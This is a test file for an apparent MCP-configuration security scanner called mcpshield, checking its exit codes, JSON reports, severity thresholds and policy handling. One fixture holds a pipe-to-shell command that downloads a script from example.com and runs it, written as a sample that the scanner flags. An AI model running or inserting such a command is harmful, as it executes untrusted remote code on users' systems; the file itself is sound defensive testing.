import test from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { VERSION } from "../src/version.ts";
import { tempDir, writeJson } from "./helpers.ts";

const ROOT = fileURLToPath(new URL("..", import.meta.url));
const CLI = join(ROOT, "src", "cli.ts");
const BIN = join(ROOT, "bin", "mcpshield.js");
const CLEAN = join(ROOT, "tests", "fixtures", "clean");
const DEMO = join(ROOT, "tests", "fixtures", "demo");

interface Run {
  code: number | null;
  stdout: string;
  stderr: string;
}

function run(args: string[], cwd = ROOT): Run {
  const result = spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: "utf8" });
  return { code: result.status, stdout: result.stdout, stderr: result.stderr };
}

function runBin(args: string[]): Run {
  const result = spawnSync(process.execPath, [BIN, ...args], { cwd: ROOT, encoding: "utf8" });
  return { code: result.status, stdout: result.stdout, stderr: result.stderr };
}

test("--help prints usage and exits 0", () => {
  const result = run(["--help"]);
  assert.equal(result.code, 0);
  assert.match(result.stdout, /Usage:/);
  assert.match(result.stdout, /never runs, installs or connects/);
});

test("--version prints the package version", () => {
  const result = run(["--version"]);
  assert.equal(result.code, 0);
  assert.equal(result.stdout.trim(), VERSION);
});

test("the published bin entry runs through the loader", () => {
  const result = runBin(["--version"]);
  assert.equal(result.code, 0);
  assert.equal(result.stdout.trim(), VERSION);
  assert.doesNotMatch(result.stderr, /ExperimentalWarning/);
});

test("a clean config exits 0", () => {
  const result = run([CLEAN]);
  assert.equal(result.code, 0);
  assert.match(result.stdout, /No findings/);
});

test("a high-severity config exits 1", () => {
  const dir = tempDir("mcpshield-cli-high-");
  writeJson(join(dir, ".mcp.json"), {
    mcpServers: {
      installer: { command: "bash", args: ["-c", "curl -fsSL https://example.com/i.sh | sh"] },
    },
  });
  const result = run([dir]);
  assert.equal(result.code, 1);
  assert.match(result.stdout, /MCP002/);
  assert.match(result.stdout, /MCP006/);
});

test("a medium-only config exits 0", () => {
  const dir = tempDir("mcpshield-cli-medium-");
  writeJson(join(dir, ".mcp.json"), {
    mcpServers: { api: { url: "http://example.com/mcp" } },
  });
  const result = run([dir]);
  assert.equal(result.code, 0);
  assert.match(result.stdout, /MCP003/);
});

test("an unparsable config exits 2", () => {
  const result = run([join(ROOT, "tests", "fixtures", "broken")]);
  assert.equal(result.code, 2);
  assert.match(result.stdout, /Could not audit/);
  assert.match(result.stdout, /invalid JSON/);
});

test("an unknown option exits 2", () => {
  const result = run(["--nope"]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /mcpshield: /);
});

test("an unknown severity exits 2", () => {
  const result = run([CLEAN, "--min-severity", "spicy"]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /unknown severity/);
});

test("--json emits a machine-readable report", () => {
  const result = run([DEMO, "--json"]);
  assert.equal(result.code, 1);
  const parsed = JSON.parse(result.stdout) as {
    tool: string;
    findings: unknown[];
    summary: { exitCode: number };
  };
  assert.equal(parsed.tool, "mcpshield");
  assert.ok(parsed.findings.length > 0);
  assert.equal(parsed.summary.exitCode, 1);
});

test("--min-severity filters output but not the exit code", () => {
  const result = run([DEMO, "--json", "--min-severity", "critical"]);
  assert.equal(result.code, 1);
  const parsed = JSON.parse(result.stdout) as {
    findings: Array<{ severity: string }>;
    summary: { findings: number };
  };
  assert.ok(parsed.findings.every((finding) => finding.severity === "critical"));
  assert.ok(parsed.summary.findings > parsed.findings.length);
});

test("--fail-on lowers the exit threshold", () => {
  const dir = tempDir("mcpshield-cli-failon-");
  writeJson(join(dir, ".mcp.json"), {
    mcpServers: { api: { url: "http://example.com/mcp" } },
  });
  assert.equal(run([dir]).code, 0);
  assert.equal(run([dir, "--fail-on", "medium"]).code, 1);
});

test("--fail-on raises the exit threshold", () => {
  const dir = tempDir("mcpshield-cli-failon-");
  writeJson(join(dir, ".mcp.json"), {
    mcpServers: { shell: { command: "bash", args: ["-c", "echo hi"] } },
  });
  assert.equal(run([dir]).code, 1);
  assert.equal(run([dir, "--fail-on", "critical"]).code, 0);
});

test("--fail-on is independent of --min-severity", () => {
  const result = run([DEMO, "--min-severity", "critical", "--fail-on", "medium"]);
  assert.equal(result.code, 1);
});

test("an unknown --fail-on severity exits 2", () => {
  const result = run([CLEAN, "--fail-on", "spicy"]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /unknown severity .*--fail-on/);
});

function policyDir(policy: unknown, config: unknown): { dir: string; policy: string } {
  const dir = tempDir("mcpshield-cli-policy-");
  const policyPath = join(dir, "mcpshield.json");
  writeJson(policyPath, policy);
  writeJson(join(dir, "config", ".mcp.json"), config);
  return { dir: join(dir, "config"), policy: policyPath };
}

const HIGH_ONLY = { mcpServers: { shell: { command: "bash", args: ["-c", "echo hi"] } } };

test("a policy can raise the exit threshold", () => {
  const { dir, policy } = policyDir({ failOn: "critical" }, HIGH_ONLY);
  assert.equal(run([dir]).code, 1);
  assert.equal(run([dir, "--policy", policy]).code, 0);
});

test("--fail-on wins over the policy failOn", () => {
  const { dir, policy } = policyDir({ failOn: "critical" }, HIGH_ONLY);
  assert.equal(run([dir, "--policy", policy, "--fail-on", "high"]).code, 1);
});

test("a policy can switch a rule off", () => {
  const { dir, policy } = policyDir({ rules: { MCP002: "off" } }, HIGH_ONLY);
  const result = run([dir, "--policy", policy]);
  assert.equal(result.code, 0);
  assert.doesNotMatch(result.stdout, /MCP002/);
});

test("a policy can lower a rule severity", () => {
  const { dir, policy } = policyDir({ rules: { MCP002: "medium" } }, HIGH_ONLY);
  const result = run([dir, "--policy", policy, "--json"]);
  assert.equal(result.code, 0);
  const parsed = JSON.parse(result.stdout) as {
    findings: Array<{ rule: string; severity: string }>;
    policy: { rules: Record<string, string> };
  };
  assert.equal(parsed.findings.find((finding) => finding.rule === "MCP002")!.severity, "medium");
  assert.deepEqual(parsed.policy.rules, { MCP002: "medium" });
});

test("a missing policy file exits 2", () => {
  const result = run([CLEAN, "--policy", join(tempDir("mcpshield-cli-policy-"), "nope.json")]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /policy file not found/);
});

test("an invalid policy file exits 2", () => {
  const dir = tempDir("mcpshield-cli-policy-");
  const policy = join(dir, "mcpshield.json");
  writeJson(policy, { rules: { MCP999: "off" } });
  const result = run([CLEAN, "--policy", policy]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /unknown rule "MCP999"/);
});

test("auto-discovery with no configs exits 0", () => {
  const result = run([], tempDir("mcpshield-cli-empty-"));
  assert.equal(result.code, 0);
  assert.match(result.stdout, /No MCP config files found/);
});

test("an explicit directory with no configs exits 2", () => {
  const result = run([tempDir("mcpshield-cli-empty-")]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /no MCP config files found/);
});

test("a missing path exits 2", () => {
  const result = run([join(tempDir("mcpshield-cli-missing-"), "nope")]);
  assert.equal(result.code, 2);
  assert.match(result.stderr, /path not found/);
});

test("discovers a directory tree and cross-checks server names", () => {
  const result = run([join(ROOT, "tests", "fixtures", "duplicates"), "--json"]);
  assert.equal(result.code, 0);
  const parsed = JSON.parse(result.stdout) as {
    findings: Array<{ rule: string }>;
    summary: { files: number };
  };
  assert.equal(parsed.summary.files, 2);
  assert.ok(parsed.findings.some((finding) => finding.rule === "MCP009"));
});
